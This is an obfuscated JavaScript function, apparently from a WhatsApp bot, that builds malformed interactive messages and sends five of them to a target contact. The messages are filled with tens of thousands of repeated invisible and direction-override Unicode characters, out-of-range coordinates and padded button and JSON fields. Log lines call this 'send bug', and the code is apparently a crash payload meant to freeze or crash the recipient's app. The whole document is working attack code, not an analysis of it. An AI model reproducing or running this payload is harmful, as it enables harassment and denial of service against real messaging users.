   async function _0x29910a(_0x471856, _0x5be516) {
      const _0x453e2e = "â€®â€Žâ€ê¦¾".repeat(25000);
      const _0x48a5d2 = "â€â€®ê¦½".repeat(6000);
      console.log("proses send bug");
      for (let _0x3e292c = 0; _0x3e292c < 5; _0x3e292c++) {
        let _0x103144 = [];
        for (let _0xa6bfdd = 0; _0xa6bfdd < 20; _0xa6bfdd++) {
          _0x103144.push({
            name: "cta_call",
            buttonParamsJson: JSON.stringify({
              display_text: _0x48a5d2
            })
          }, {
            name: "galaxy_message",
            buttonParamsJson: JSON.stringify({
              display_text: _0x48a5d2
            })
          });
        }
        let _0x3561b6 = {
          viewOnceMessage: {
            message: {
              interactiveMessage: {
                header: {
                  title: _0x453e2e,
                  hasMediaAttachment: true,
                  locationMessage: {
                    degreesLatitude: 99999999,
                    degreesLongitude: -99999999,
                    name: _0x453e2e,
                    address: _0x453e2e
                  }
                },
                body: {
                  text: _0x453e2e
                },
                footer: {
                  text: _0x453e2e
                },
                nativeFlowMessage: {
                  buttons: _0x103144,
                  messageParamsJson: "{}".repeat(1000)
                },
                contextInfo: {
                  mentionedJid: [_0x5be516],
                  forwardingScore: 1,
                  isForwarded: false,
                  externalAdReply: {
                    title: _0x453e2e,
                    body: _0x453e2e,
                    mediaType: 2,
                    thumbnail: Buffer.alloc(0),
                    renderLargerThumbnail: true,
                    sourceUrl: " "
                  }
                }
              }
            }
          }
        };
        await _0x471856.relayMessage(_0x5be516, _0x3561b6, {
          messageId: "NZ-" + crypto.randomBytes(8).toString("hex").toUpperCase(),
          participant: {
            jid: _0x5be516
          }
        }).catch(_0x3fba47 => {});
        console.log("succes send bug");
        await new Promise(_0x49fc16 => setTimeout(_0x49fc16, 200));
      }
